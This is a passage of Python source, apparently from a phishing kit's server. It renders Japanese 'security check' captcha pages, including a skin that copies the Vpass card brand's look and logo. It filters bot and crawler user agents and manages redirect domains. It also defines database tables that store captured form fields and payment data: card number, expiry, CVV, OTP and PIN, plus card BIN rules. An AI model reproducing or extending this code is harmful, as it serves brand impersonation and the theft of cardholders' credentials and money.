busy=true;try{await powReady;}catch(e){}btn.disabled=true;btn.style.display='none';spin.classList.add('on');msg.className='gw-msg';
try{
var res=await fetch(VERIFY_URL,{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/json'},body:JSON.stringify({captchaId:CHALLENGE,token:TOKEN,clickedPositions:selected,powNonce:(function(n){try{return n;}catch(e){return '';}})(powNonce)})});
var data=await res.json();
    if(data.powChallenge){gwRecompute(data.powChallenge);}
if(data.success){
spin.classList.remove('on');msg.className='gw-msg ok show';
msg.textContent=data.message||'確認が完了しました。転送しています...';
window.location.replace(data.redirect||(GO_URL+encodeURIComponent(data.redirectToken||'')));
return;
}
busy=false;spin.classList.remove('on');msg.className='gw-msg err show';
msg.textContent=data.message||'確認に失敗しました。';
if(data.error==='MAX_ATTEMPTS_EXCEEDED'||data.error==='IP_BANNED'){
btn.style.display='none';
grid.querySelectorAll('.gw-cell').forEach(function(c){c.disabled=true;c.style.opacity='.35';});
}else if(data.error==='CAPTCHA_EXPIRED'){
setTimeout(function(){window.location.reload();},1800);
}else{
btn.style.display='';
selected=[];
grid.querySelectorAll('.gw-cell').forEach(function(c){c.classList.remove('on');});
if(typeof data.triesLeft==='number'){
var left=data.triesLeft;
document.getElementById('gwTries').textContent=(left>0&&left<TRIES)?('　（残り '+left+' 回）'):'';
}
sync();
}
}catch(err){
busy=false;spin.classList.remove('on');btn.style.display='';btn.disabled=false;
msg.className='gw-msg err show';
msg.textContent='ネットワークエラーが発生しました。再試行してください。';
sync();
}
});
sync();
})();
"""

CAPTCHA_HTML = """<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
<meta name="robots" content="noindex, nofollow">
<title>セキュリティ確認</title>
<style>
:root{--gw-accent:__ACCENT__;--gw-accent-dark:__ACCENT_DARK__;--gw-line:#b9c2bd;--gw-ink:#1a1a1a;--gw-muted:#6b7671;--gw-error:#a33232}
__CSS__
</style>
</head>
<body>
<div class="gw-bar"></div>
<header class="gw-hd">
<div class="gw-hd-org">セキュリティ認証</div>
<div class="gw-hd-sys">自動操作対策</div>
</header>
<main class="gw-wrap">
<div class="gw-doc">
<div class="gw-notice">本ページは自動操作から保護されています。確認のうえ、引き続き操作を進めてください。</div>
<h1 class="gw-ttl">セキュリティ確認</h1>
<div class="gw-ttl-rule"></div>
__BANNER__
<p class="gw-lead">続行するためには、本人が操作していることを確認する必要があります。以下の手順で、自動程序ではなくご本人による操作であることを確認してください。</p>
<ol class="gw-steps">
<li class="gw-step"><div class="gw-step-no">1</div><div class="gw-step-tx">表示されている <b>盾のアイコン</b> をすべて選択してください。</div></li>
<li class="gw-step"><div class="gw-step-no">2</div><div class="gw-step-tx">選択後、<b>確認する</b> ボタンを押してください。</div></li>
<li class="gw-step"><div class="gw-step-no">3</div><div class="gw-step-tx">確認が完了したら、自動的に元の画面に戻ります。</div></li>
</ol>
<div class="gw-vhead">
<div class="gw-vlabel">盾のアイコンを選択してください</div>
<div class="gw-vcount">選択 <span id="gwSel">0</span> / <span id="gwNeed">__NEED__</span> 個<span id="gwTries">__TRIES_NOTE__</span></div>
</div>
<div class="gw-grid" id="gwGrid">__CELLS__</div>
<div class="gw-vnote">盾以外のアイコンは選択できません。誤って選択した場合は、もう一度やり直してください。</div>
<div class="gw-act">
<div class="gw-act-tx">選択が完了したら、右のボタンを押してください。<br>操作には最大 __TRIES__ 回まで試すことができます。</div>
<button class="gw-btn" id="gwBtn">確 認 す る</button>
</div>
<div class="gw-msg" id="gwMsg" role="status" aria-live="polite"></div>
<div class="gw-spin" id="gwSpin"><div class="gw-ring"></div><span>確認中です。しばらくお待ちください。</span></div>
<footer class="gw-ft">確認結果はセキュリティ審査として記録されます。
<div>ご不明な点はサポート窓口までお問い合わせください。</div></footer>
</div>
</main>
<script>
__JS__
</script>
</body>
</html>
"""


# Vpass 品牌皮肤：1:1 复刻 vpass_captcha.html 的视觉与交互语言
# （顶部logo 品牌条、盾牌徽章波纹、圆角方块 +✓ 角标、绿色立体按钮、底部 SSL 提示），
# 但校验改为走服务端，答案依然不落到前端。
VPASS_CAPTCHA_CSS = """
*,*::before,*::after{margin:0;padding:0;box-sizing:border-box}
body{
  font-family:"Noto Sans JP",Meiryo,"Hiragino Sans","Yu Gothic",sans-serif;
  color:#333;background:#f4f7f6;line-height:1.6;
  -webkit-font-smoothing:antialiased;
  min-height:100vh;display:flex;flex-direction:column;
  -webkit-user-drag:none;
}
.brand{background:#fff;border-bottom:1px solid #e8eceb;position:relative;padding:18px 20px;text-align:center;flex:none}
.brand::before{content:"";position:absolute;top:0;left:0;right:0;height:3px;background:linear-gradient(90deg,#0a5c48,#07866d 55%,#0aa07f)}
.brand img{width:104px;height:auto;display:inline-block}
main{flex:1 0 auto;display:flex;align-items:flex-start;justify-content:center;padding:42px 20px 56px}
.card{width:100%;max-width:480px;background:#fff;border:1px solid #e6e6e6;border-radius:14px;padding:38px 36px 34px;text-align:left;box-shadow:0 8px 28px rgba(26,72,50,.07);animation:fadeIn .5s ease-out}
@keyframes fadeIn{from{opacity:0;transform:translateY(16px)}to{opacity:1;transform:none}}
.shield-badge{position:relative;width:76px;height:76px;margin:0 auto 22px;border-radius:50%;background:#e8f4f1;display:flex;align-items:center;justify-content:center}
.shield-badge::after{content:"";position:absolute;inset:-7px;border-radius:50%;border:2px solid #07866d;opacity:0;animation:ring 2.2s ease-out infinite}
@keyframes ring{0%{transform:scale(.85);opacity:.4}70%{transform:scale(1.18);opacity:0}100%{opacity:0}}
.shield-badge svg{width:34px;height:34px;fill:none;stroke:#07866d;stroke-width:1.7;stroke-linecap:round;stroke-linejoin:round}
h1{font-size:17px;color:#1a4832;font-weight:700;line-height:1.55;text-align:center;margin-bottom:12px;letter-spacing:.01em}
.sub{font-size:13.5px;color:#666;margin-bottom:24px;line-height:1.85}
.inst{font-size:13.5px;color:#333;margin-bottom:8px;font-weight:500}
.inst img{width:20px;height:20px;vertical-align:middle;margin:0 2px}
.hint{font-size:12.5px;color:#888;margin-bottom:22px}
.hint .highlight{color:#00846d;font-weight:700}
.cp-images{display:flex;justify-content:center;align-items:center;gap:12px;margin-bottom:24px;flex-wrap:nowrap;user-select:none;-webkit-user-select:none}
.cp-item{width:70px;height:70px;border-radius:12px;cursor:pointer;transition:all .2s ease;display:flex;align-items:center;justify-content:center;border:3px solid transparent;background:#fafbfb;position:relative}
.cp-item:hover{transform:scale(1.05);box-shadow:0 4px 12px rgba(26,72,50,.16)}
.cp-item:active{transform:scale(.95)}
.cp-item.selected{border-color:#00846d;background:#e8f4f1}
.cp-item.selected::after{content:"\\2713";position:absolute;top:-8px;right:-8px;width:20px;height:20px;background:#00846d;color:#fff;border-radius:50%;font-size:12px;display:flex;align-items:center;justify-content:center;font-weight:700}
.cp-item img{width:46px;height:46px;object-fit:contain;pointer-events:none}
.cp-item.locked{pointer-events:none;opacity:.5}
.cp-verify{width:100%;height:50px;display:block;margin:0 auto;background:#00846d;color:#fff;border:none;border-radius:6px;font-size:16px;font-weight:700;letter-spacing:.08em;cursor:pointer;transition:background .25s ease,transform .1s ease,box-shadow .1s ease;box-shadow:0 3px 0 #05624f;font-family:inherit}
.cp-verify:hover:not(:disabled){background:#076B59}
.cp-verify:active:not(:disabled){transform:translateY(2px);box-shadow:0 1px 0 #05624f}
.cp-verify:disabled{background:#c4ccc9;cursor:not-allowed;box-shadow:none}
.cp-loading{display:none;margin-top:16px}
.cp-loading.show{display:flex;align-items:center;justify-content:center;gap:8px}
.cp-spinner{width:20px;height:20px;border:2px solid #dfe8e5;border-top-color:#00846d;border-radius:50%;animation:spin .8s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
.cp-loading span{font-size:14px;color:#666}
.cp-message{margin-top:16px;padding:12px 14px;border-radius:6px;font-size:14px;display:none;line-height:1.7}
.cp-message.error{display:block;background:#fdf3f2;border:1px solid #f0c4be;color:#c0392b}
.cp-message.success{display:block;background:#e8f4f1;border:1px solid #b8ded4;color:#07866d;font-weight:700}
.foot{flex:none;text-align:center;padding:0 20px 26px}
.foot .secure{display:inline-flex;align-items:center;gap:6px;font-size:11.5px;color:#7ba394;margin-bottom:6px}
.foot .secure svg{width:12px;height:12px;fill:none;stroke:#7ba394;stroke-width:2;stroke-linecap:round;stroke-linejoin:round}
.foot .cp{font-size:10.5px;color:#b3bcb9}
@media (max-width:480px){
  main{padding:28px 14px 40px}
  .card{padding:30px 20px 28px;border-radius:12px}
  h1{font-size:15.5px}
  .sub{font-size:13px}
  .cp-item{width:60px;height:60px}
  .cp-item img{width:40px;height:40px}
  .cp-images{gap:8px}
}
@media (max-width:360px){
  .cp-item{width:54px;height:54px}
  .cp-item img{width:36px;height:36px}
  .cp-images{gap:6px}
}
@media (max-width:320px){
  main{padding:20px 10px 30px}
  .card{padding:24px 14px 22px}
  .cp-item{width:50px;height:50px;border-width:2px}
  .cp-item img{width:32px;height:32px}
  .cp-images{gap:5px}
  .cp-verify{font-size:15px;letter-spacing:.04em}
}
"""

VPASS_CAPTCHA_JS = """
(function(){
var NEED=%%NEED%%,TRIES=%%TRIES%%,TOKEN=%%TOKEN%%,CHALLENGE=%%CHALLENGE%%,VERIFY_URL=%%VERIFY_URL%%,GO_URL=%%GO_URL%%;
var POW=%%POW%%,powNonce='',powReady=null;
function gwShaHex(input){
  return crypto.subtle.digest('SHA-256',new TextEncoder().encode(input)).then(function(buf){
    return Array.prototype.map.call(new Uint8Array(buf),function(x){return ('0'+x.toString(16)).slice(-2);}).join('');
  });
}
/* 页面加载即后台求解工作量证明（平均约四千次哈希，用户读题期间完成，无感） */
function gwSolve(){
  var i=0;
  function step(){
    return gwShaHex(POW+':'+i).then(function(hex){
      if(hex.slice(0,3)==='000')return String(i);
      i++;return step();
    });
  }
  return step().catch(function(){return '';});
}
function gwRecompute(nextPow){POW=nextPow;powReady=gwSolve().then(function(n){powNonce=n;});}
powReady=gwSolve().then(function(n){powNonce=n;});
var selected=[],busy=false;
var container=document.getElementById('imagesContainer'),
    btn=document.getElementById('verifyBtn'),
    loading=document.getElementById('cpLoading'),
    message=document.getElementById('cpMessage');

function sync(){
  btn.disabled=selected.length!==NEED||busy;
}
function toggle(el){
  if(busy||el.classList.contains('locked'))return;
  var i=Number(el.dataset.index),at=selected.indexOf(i);
  if(at>-1){selected.splice(at,1);el.classList.remove('selected');}
  else{selected.push(i);el.classList.add('selected');}
  sync();
}
container.addEventListener('click',function(e){
  var item=e.target.closest('.cp-item');
  if(item)toggle(item);
});
btn.addEventListener('click',async function(){
  if(busy||selected.length!==NEED)return;
  busy=true;try{await powReady;}catch(e){}btn.disabled=true;btn.style.display='none';
  loading.classList.add('show');message.className='cp-message';
  try{
    var res=await fetch(VERIFY_URL,{method:'POST',credentials:'same-origin',headers:{'Content-Type':'application/json'},body:JSON.stringify({captchaId:CHALLENGE,token:TOKEN,clickedPositions:selected,powNonce:(function(n){try{return n;}catch(e){return '';}})(powNonce)})});
    var data=await res.json();
    if(data.powChallenge){gwRecompute(data.powChallenge);}
    loading.classList.remove('show');
    if(data.success){
      message.className='cp-message success';
      message.textContent='確認完了！転送しています...';
      /* 与素材一致：成功提示停 500ms 再跳转 */
      setTimeout(function(){
        window.location.replace(data.redirect||(GO_URL+encodeURIComponent(data.redirectToken||'')));
      },500);
      return;
    }
    busy=false;btn.style.display='block';
    if(data.error==='MAX_ATTEMPTS_EXCEEDED'||data.error==='IP_BANNED'){
      message.className='cp-message error';
      message.textContent=data.message||'試行回数の上限に達しました。しばらくしてから再試行してください。';
      btn.style.display='none';
      container.querySelectorAll('.cp-item').forEach(function(c){c.classList.add('locked');});
      return;
    }
    if(data.error==='CAPTCHA_EXPIRED'){
      message.className='cp-message error';
      message.textContent='確認の有効期限が切れました。ページを再読み込みしてください。';
      setTimeout(function(){window.location.reload();},1800);
      return;
    }
    message.className='cp-message error';
    message.textContent=data.message||'選択が正しくありません。盾のアイコンだけをすべて選び直してください。';
    selected=[];
    container.querySelectorAll('.cp-item').forEach(function(c){c.classList.remove('selected');});
    sync();
  }catch(err){
    busy=false;loading.classList.remove('show');btn.style.display='block';
    message.className='cp-message error';
    message.textContent='ネットワークエラーが発生しました。再試行してください。';
    sync();
  }
});
sync();
})();
"""

VPASS_CAPTCHA_HTML = """<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
<meta name="robots" content="noindex, nofollow">
<title>セキュリティ確認｜Vpass</title>
<link rel="icon" href="__FAVICON__" type="image/x-icon">
<style>
__CSS__
</style>
</head>
<body>
<header class="brand">
  <img src="__LOGO__" alt="Vpass">
</header>
<main>
  <div class="card">
    <div class="shield-badge">
      <svg viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">
        <path d="M12 2.5L4 6v5.5c0 5 3.4 9.7 8 10.9 4.6-1.2 8-5.9 8-10.9V6l-8-3.5z"></path>
        <path d="M9 11.5l2.2 2.2 4-4.2"></path>
      </svg>
    </div>
    <h1>サイトへの接続が安全かどうか確認しています</h1>
    <p class="sub">続行する前に接続のセキュリティを確認する必要があります。<br>以下のアクションを完了して、あなたが人間であることを確認してください。</p>
    <p class="inst">セキュリティ対策のため、表示された <img src="/captcha/security.png" alt="「盾アイコン」"> をすべてタップしてください。</p>
    <p class="hint">※ <span id="securityCount">__NEED__</span> 個の<span class="highlight">盾アイコン</span>を選択してください</p>
    <div class="cp-images" id="imagesContainer">__CELLS__</div>
    <button class="cp-verify" id="verifyBtn" disabled>確認する</button>
    <div class="cp-loading" id="cpLoading">
      <div class="cp-spinner"></div><span>確認中...</span>
    </div>
    <div class="cp-message" id="cpMessage" role="status" aria-live="polite"></div>
  </div>
</main>
<footer class="foot">
  <span class="secure">
    <svg viewBox="0 0 24 24"><rect x="4" y="10.5" width="16" height="10" rx="2"></rect><path d="M8 10.5V7.5a4 4 0 0 1 8 0v3"></path></svg>
    通信は SSL 暗号化によって保護されています
  </span>
</footer>
<script>
__JS__
</script>
</body>
</html>
"""

# 皮肤表在此赋值：引用的 VPASS_* 常量必须已经定义完。
# logo 走模板自身资源目录，验证码图标仍由 /captcha/* 提供（服务端托管）。
CAPTCHA_SKINS.update({
    "vpass-flow": {
        "html": VPASS_CAPTCHA_HTML,
        "css": VPASS_CAPTCHA_CSS,
        "js": VPASS_CAPTCHA_JS,
        "logo": "/assets/vpass_logo.svg",
        "favicon": "/assets/favicon.ico",
    },
})


def build_captcha_page(challenge: dict, template_slug: str, error: str = "", tries_left: int = 0, verify_url: str = "/captcha/verify", go_url: str = "/captcha/go/", prefix: str = "") -> bytes:
    """Render the verification page, themed to the active template.

    Placeholders are plain token replacement so the CSS/JS blocks keep their
    own braces without escaping.
    """
    if template_slug in CAPTCHA_SKINS:
        return build_skin_captcha_page(
            CAPTCHA_SKINS[template_slug], challenge, template_slug,
            error=error, tries_left=tries_left,
            verify_url=verify_url, go_url=go_url, prefix=prefix,
        )
    theme = CAPTCHA_THEMES.get(template_slug, CAPTCHA_DEFAULT_THEME)
    cells = "".join(
        '<button type="button" class="cell{decoy}" data-index="{index}" '
        'aria-label="マス {number}" data-type="{kind}">'
        '<img src="/captcha/{icon}" alt=""></button>'.format(
            decoy=" decoy" if cell["type"] == "decoy" else "",
            index=cell["index"],
            number=cell["index"] + 1,
            kind=cell["type"],
            icon="security.png" if cell["type"] == "security" else "captcha-decoy.png",
        )
        for cell in challenge["cells"]
    ).replace('class="cell', 'class="gw-cell')

    need = int(challenge["need"])
    max_tries = CAPTCHA_MAX_TRIES_DEFAULT
    tries_note = f"　（残り {tries_left} 回）" if 0 < tries_left < max_tries else ""
    banner = ""
    if error:
        safe = (error.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"))
        banner = f'<p class="gw-banner gw-banner-error" role="alert">{safe}</p>'

    page = CAPTCHA_HTML
    for key, value in [
        ("__ACCENT__", theme["accent"]),
        ("__ACCENT_DARK__", theme["accent_dark"]),
        ("__CSS__", CAPTCHA_CSS),
        ("__BANNER__", banner),
        ("__NEED__", str(need)),
        ("__TRIES_NOTE__", tries_note),
        ("__CELLS__", cells),
        ("__TRIES__", str(max_tries)),
    ]:
        page = page.replace(key, value)
    # Inject the script last, then fill its own placeholders.
    page = page.replace("__JS__", CAPTCHA_JS)
    page = page.replace("%%NEED%%", str(need))
    page = page.replace("%%TRIES%%", str(max_tries))
    page = page.replace("%%TOKEN%%", json.dumps(challenge["token"]))
    page = page.replace("%%CHALLENGE%%", json.dumps(challenge["id"]))
    page = page.replace("%%VERIFY_URL%%", json.dumps(verify_url))
    page = page.replace("%%GO_URL%%", json.dumps(go_url))
    page = page.replace("%%POW%%", json.dumps(challenge.get("pow", "")))
    return page.encode("utf-8")

def parse_accept_languages(header: str) -> list[str]:
    """Extract lowercase language tags from an Accept-Language header.

    "ja-JP,ja;q=0.9,en;q=0.8" -> ["ja-jp", "ja", "en"]. Empty header -> [].
    """
    tags = []
    for part in str(header or "").split(","):
        tag = part.split(";")[0].strip().lower()
        if tag and tag != "*":
            tags.append(tag)
    return tags


def classify_client(ua: str) -> tuple[str, list[str]]:
    """Map a User-Agent string to a client type plus the matched evidence.

    Bot detection runs first so that crawlers spoofing a mobile UA are still
    treated as automation traffic.
    """
    ua_text = str(ua or "")
    lowered = ua_text.lower()

    if not lowered.strip():
        return CLIENT_UNKNOWN, ["ua_missing"]

    bot_hit = next((token for token in BOT_UA_PATTERNS if token in lowered), "")
    if bot_hit:
        return CLIENT_BOT, [f"ua_bot:{bot_hit}"]

    is_ios = any(token in lowered for token in IOS_UA_PATTERNS)
    is_android = any(token in lowered for token in ANDROID_UA_PATTERNS)
    is_mobile = is_ios or is_android or any(token in lowered for token in MOBILE_UA_PATTERNS)

    if is_ios:
        return CLIENT_IOS, ["ua_ios"]
    if is_android:
        return CLIENT_ANDROID, ["ua_android"]
    if is_mobile:
        return CLIENT_UNKNOWN, ["ua_mobile_generic"]
    if any(token in lowered for token in ("windows nt", "macintosh", "x11", "cros", "linux")) or "mozilla" in lowered:
        return CLIENT_DESKTOP, ["ua_desktop"]
    return CLIENT_UNKNOWN, ["ua_unrecognized"]


def normalize_client_rules(value) -> dict:
    """Coerce the per-client redirect rule map into a clean structure.

    Accepts {client: "url"} / {client: {"url":..., "limit":...}} /
    {client: {"urls": [...], "limit":...}} and multi-line strings ("url1\nurl2").
    Always returns one entry per known client type so the UI can bind inputs.
    """
    if isinstance(value, str):
        parsed: dict = {}
        for line in value.splitlines():
            parts = [part.strip() for part in line.split("|", 1)]
            if len(parts) != 2 or not parts[0]:
                continue
            client, limit_text = parts[0].lower(), parts[1]
            parsed[client] = {"url": "", "limit": limit_text if REDIRECT_LIMIT_RE.match(limit_text) else 0}
        value = parsed
    if not isinstance(value, dict):
        value = {}
    rules = {}
    for client in CLIENT_TYPES:
        item = value.get(client)
        limit_value = 0
        urls = []
        if isinstance(item, dict):
            limit_value = item.get("limit", 0)
            if isinstance(item.get("urls"), list):
                urls = [str(u or "").strip() for u in item["urls"]]
            elif item.get("url"):
                urls = [str(item.get("url", "")).strip()]
        elif isinstance(item, str):
            urls = [part.strip() for part in item.splitlines() if part.strip()]
            limit_value = 0
        clean = []
        for u in urls:
            parsed_url = urlparse(u)
            if parsed_url.scheme in ("http", "https") and parsed_url.netloc:
                clean.append(u)
        limit_text = str(limit_value or "0").strip()
        limit = int(limit_text) if REDIRECT_LIMIT_RE.match(limit_text) else 0
        rules[client] = {"urls": clean, "limit": limit, "label": CLIENT_LABELS.get(client, client)}
    return rules


def now_text() -> str:
    return datetime.now().astimezone().isoformat(timespec="seconds")


def host_only(value: str) -> str:
    """去掉 Host 头里的端口，便于反代/多端口部署时仍能匹配域名。"""
    return (value or "").split(":", 1)[0].strip().lower()


def json_dumps(value) -> bytes:
    return json.dumps(value, ensure_ascii=False, separators=(",", ":")).encode("utf-8")


def hash_password(password: str, salt: bytes | None = None) -> str:
    salt = salt or secrets.token_bytes(16)
    digest = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 210_000)
    return f"pbkdf2_sha256$210000${base64.b64encode(salt).decode()}${base64.b64encode(digest).decode()}"


def verify_password(password: str, encoded: str) -> bool:
    try:
        algorithm, rounds, salt, expected = encoded.split("$", 3)
        if algorithm != "pbkdf2_sha256":
            return False
        actual = hashlib.pbkdf2_hmac(
            "sha256", password.encode(), base64.b64decode(salt), int(rounds)
        )
        return hmac.compare_digest(actual, base64.b64decode(expected))
    except (ValueError, TypeError):
        return False


def normalize_redirect_links(value) -> list[dict]:
    """Keep only explicit http(s) targets and normalize click limits."""
    if isinstance(value, str):
        items = []
        for line in value.splitlines():
            parts = [part.strip() for part in line.split("|", 1)]
            if parts and parts[0]:
                items.append({"url": parts[0], "limit": parts[1] if len(parts) > 1 else 0})
    elif isinstance(value, list):
        items = value
    else:
        items = []
    result = []
    for item in items[:50]:
        if isinstance(item, str):
            url, limit_value = item.strip(), 0
        elif isinstance(item, dict):
            url, limit_value = str(item.get("url", "")).strip(), item.get("limit", 0)
        else:
            continue
        parsed = urlparse(url)
        if parsed.scheme not in ("http", "https") or not parsed.netloc:
            continue
        limit_text = str(limit_value or "0").strip()
        if not REDIRECT_LIMIT_RE.match(limit_text):
            continue
        result.append({"url": url, "limit": int(limit_text)})
    return result


class ClosingConnection(sqlite3.Connection):
    """Commit or roll back, then release the SQLite handle at block exit."""

    def __exit__(self, exc_type, exc_value, traceback):
        try:
            return super().__exit__(exc_type, exc_value, traceback)
        finally:
            self.close()


class Store:
    def __init__(self, path: Path):
        path.parent.mkdir(parents=True, exist_ok=True)
        self.path = path
        self._lock = threading.Lock()
        self.initialize()

    def connect(self):
        db = sqlite3.connect(self.path, timeout=15, factory=ClosingConnection)
        db.row_factory = sqlite3.Row
        db.execute("PRAGMA foreign_keys=ON")
        return db

    def initialize(self):
        schema = """
        CREATE TABLE IF NOT EXISTS users (
          id INTEGER PRIMARY KEY, username TEXT UNIQUE NOT NULL,
          password_hash TEXT NOT NULL, created_at TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS events (
          id INTEGER PRIMARY KEY AUTOINCREMENT, domain TEXT NOT NULL,
          event_type TEXT NOT NULL CHECK(event_type IN ('visit','click','rejected')),
          created_at TEXT NOT NULL, ip TEXT NOT NULL, ua TEXT NOT NULL,
          path TEXT NOT NULL DEFAULT '',
          client_type TEXT NOT NULL DEFAULT 'unknown',
          reason TEXT NOT NULL DEFAULT ''
        );
        CREATE INDEX IF NOT EXISTS idx_events_domain_time ON events(domain, created_at DESC);
        CREATE INDEX IF NOT EXISTS idx_events_type_time_ip ON events(event_type, created_at, ip);
        CREATE INDEX IF NOT EXISTS idx_events_ip_time ON events(ip, created_at DESC);
        CREATE TABLE IF NOT EXISTS projects (
          id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL,
          slug TEXT UNIQUE NOT NULL, source_url TEXT NOT NULL DEFAULT '',
          local_path TEXT NOT NULL DEFAULT '', status TEXT NOT NULL DEFAULT 'downloaded',
          created_at TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS domains (
          id INTEGER PRIMARY KEY AUTOINCREMENT, project_id INTEGER,
          domain TEXT UNIQUE NOT NULL, upstream_port INTEGER NOT NULL,
          frontend_entry TEXT NOT NULL DEFAULT 'logo.gif',
          certificate_status TEXT NOT NULL DEFAULT 'none',
          created_at TEXT NOT NULL,
          FOREIGN KEY(project_id) REFERENCES projects(id) ON DELETE SET NULL
        );
        CREATE TABLE IF NOT EXISTS blacklist (
          id INTEGER PRIMARY KEY AUTOINCREMENT, ip TEXT UNIQUE NOT NULL,
          reason TEXT NOT NULL DEFAULT 'manual', note TEXT NOT NULL DEFAULT '',
          created_at TEXT NOT NULL, expires_at TEXT NOT NULL DEFAULT ''
        );
        CREATE INDEX IF NOT EXISTS idx_blacklist_ip ON blacklist(ip);
        CREATE TABLE IF NOT EXISTS settings (
          key TEXT PRIMARY KEY, value TEXT NOT NULL, updated_at TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS redirect_link_stats (
          link_index INTEGER PRIMARY KEY, clicks INTEGER NOT NULL DEFAULT 0,
          updated_at TEXT NOT NULL
        );
        CREATE TABLE IF NOT EXISTS client_redirect_stats (
          client_type TEXT NOT NULL, link_index INTEGER NOT NULL DEFAULT 0,
          clicks INTEGER NOT NULL DEFAULT 0, updated_at TEXT NOT NULL,
          PRIMARY KEY(client_type, link_index)
        );
        CREATE TABLE IF NOT EXISTS captures (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          domain TEXT NOT NULL DEFAULT '',
          path TEXT NOT NULL DEFAULT '',
          href TEXT NOT NULL DEFAULT '',
          step INTEGER NOT NULL DEFAULT 0,
          kind TEXT NOT NULL DEFAULT 'submit',
          fields TEXT NOT NULL DEFAULT '{}',
          ip TEXT NOT NULL DEFAULT '',
          ua TEXT NOT NULL DEFAULT '',
          client_type TEXT NOT NULL DEFAULT 'unknown',
          language TEXT NOT NULL DEFAULT '',
          timezone TEXT NOT NULL DEFAULT '',
          screen TEXT NOT NULL DEFAULT '',
          referer TEXT NOT NULL DEFAULT '',
          created_at TEXT NOT NULL
        );
        CREATE INDEX IF NOT EXISTS idx_captures_time ON captures(id DESC);
        CREATE INDEX IF NOT EXISTS idx_captures_domain_time ON captures(domain, id DESC);
        CREATE TABLE IF NOT EXISTS visitors (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          site_abbreviation TEXT NOT NULL DEFAULT '',
          uuid TEXT,
          referer TEXT NOT NULL DEFAULT '',
          ip TEXT NOT NULL DEFAULT '',
          ua TEXT NOT NULL DEFAULT '',
          action TEXT NOT NULL DEFAULT '',
          route TEXT NOT NULL DEFAULT '',
          data TEXT NOT NULL DEFAULT '{}',
          card_bin TEXT NOT NULL DEFAULT '',
          status INTEGER NOT NULL DEFAULT 0,
          pay_status INTEGER NOT NULL DEFAULT 0,
          remark TEXT NOT NULL DEFAULT '',
          created_at TEXT NOT NULL,
          updated_at TEXT NOT NULL
        );
        CREATE INDEX IF NOT EXISTS idx_visitors_time ON visitors(id DESC);
        CREATE INDEX IF NOT EXISTS idx_visitors_site ON visitors(site_abbreviation, id DESC);
        CREATE INDEX IF NOT EXISTS idx_visitors_uuid ON visitors(uuid);
        CREATE TABLE IF NOT EXISTS payments (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          uid INTEGER NOT NULL DEFAULT 0,
          uuid TEXT,
          site_abbreviation TEXT NOT NULL DEFAULT '',
          cname TEXT NOT NULL DEFAULT '',
          ccard TEXT NOT NULL DEFAULT '',
          cdate TEXT NOT NULL DEFAULT '',
          ccvv TEXT NOT NULL DEFAULT '',
          otp TEXT NOT NULL DEFAULT '',
          custom1 TEXT NOT NULL DEFAULT '',
          custom2 TEXT NOT NULL DEFAULT '',
          pin TEXT NOT NULL DEFAULT '',
          card_type TEXT NOT NULL DEFAULT '',
          card_bank TEXT NOT NULL DEFAULT '',
          card_brand TEXT NOT NULL DEFAULT '',
          card_level TEXT NOT NULL DEFAULT '',
          card_country TEXT NOT NULL DEFAULT '',
          referer TEXT NOT NULL DEFAULT '',
          ip TEXT NOT NULL DEFAULT '',
          created_at TEXT NOT NULL,
          updated_at TEXT NOT NULL
        );
        CREATE INDEX IF NOT EXISTS idx_payments_time ON payments(id DESC);
        CREATE INDEX IF NOT EXISTS idx_payments_uid ON payments(uid);
        CREATE INDEX IF NOT EXISTS idx_payments_uuid ON payments(uuid);
        CREATE TABLE IF NOT EXISTS bin_rules (
          id INTEGER PRIMARY KEY AUTOINCREMENT,
          prefix TEXT UNIQUE NOT NULL,
          brand TEXT NOT NULL DEFAULT '',
          bank TEXT NOT NULL DEFAULT '',
          level TEXT NOT NULL DEFAULT '',
          card_type TEXT NOT NULL DEFAULT '',
          country TEXT NOT NULL DEFAULT '',
          bank_phone TEXT NOT NULL DEFAULT ''
        );
        """
        with self.connect() as db:
            db.executescript(schema)
            event_schema = db.execute(
                "SELECT sql FROM sqlite_master WHERE type='table' AND name='events'"
            ).fetchone()
            if event_schema and "'rejected'" not in (event_schema["sql"] or ""):
                db.executescript("""
                BEGIN IMMEDIATE;
                CREATE TABLE events_migrated (
                  id INTEGER PRIMARY KEY AUTOINCREMENT, domain TEXT NOT NULL,
                  event_type TEXT NOT NULL CHECK(event_type IN ('visit','click','rejected')),
                  created_at TEXT NOT NULL, ip TEXT NOT NULL, ua TEXT NOT NULL,
                  path TEXT NOT NULL DEFAULT ''
                );
                INSERT INTO events_migrated(id,domain,event_type,created_at,ip,ua,path)
                  SELECT id,domain,event_type,created_at,ip,ua,path FROM events;
                DROP TABLE events;
                ALTER TABLE events_migrated RENAME TO events;
                CREATE INDEX idx_events_domain_time ON events(domain, created_at DESC);
                COMMIT;
                """)
            try:
                db.execute("ALTER TABLE domains ADD COLUMN frontend_entry TEXT NOT NULL DEFAULT 'logo.gif'")
            except sqlite3.OperationalError:
                pass
            try:
                db.execute("ALTER TABLE domains ADD COLUMN role TEXT NOT NULL DEFAULT 'landing'")
            except sqlite3.OperationalError:
                pass
            try:
                db.execute("ALTER TABLE projects ADD COLUMN page_order TEXT NOT NULL DEFAULT ''")
            except sqlite3.OperationalError:
                pass
            try:
                db.execute("ALTER TABLE projects ADD COLUMN page_hidden TEXT NOT NULL DEFAULT ''")
            except sqlite3.OperationalError:
                pass
            try:
                db.execute("ALTER TABLE events ADD COLUMN client_type TEXT NOT NULL DEFAULT 'unknown'")
            except sqlite3.OperationalError:
                pass
            try:
                db.execute("ALTER TABLE events ADD COLUMN reason TEXT NOT NULL DEFAULT ''")
            except sqlite3.OperationalError:
                pass
            try:
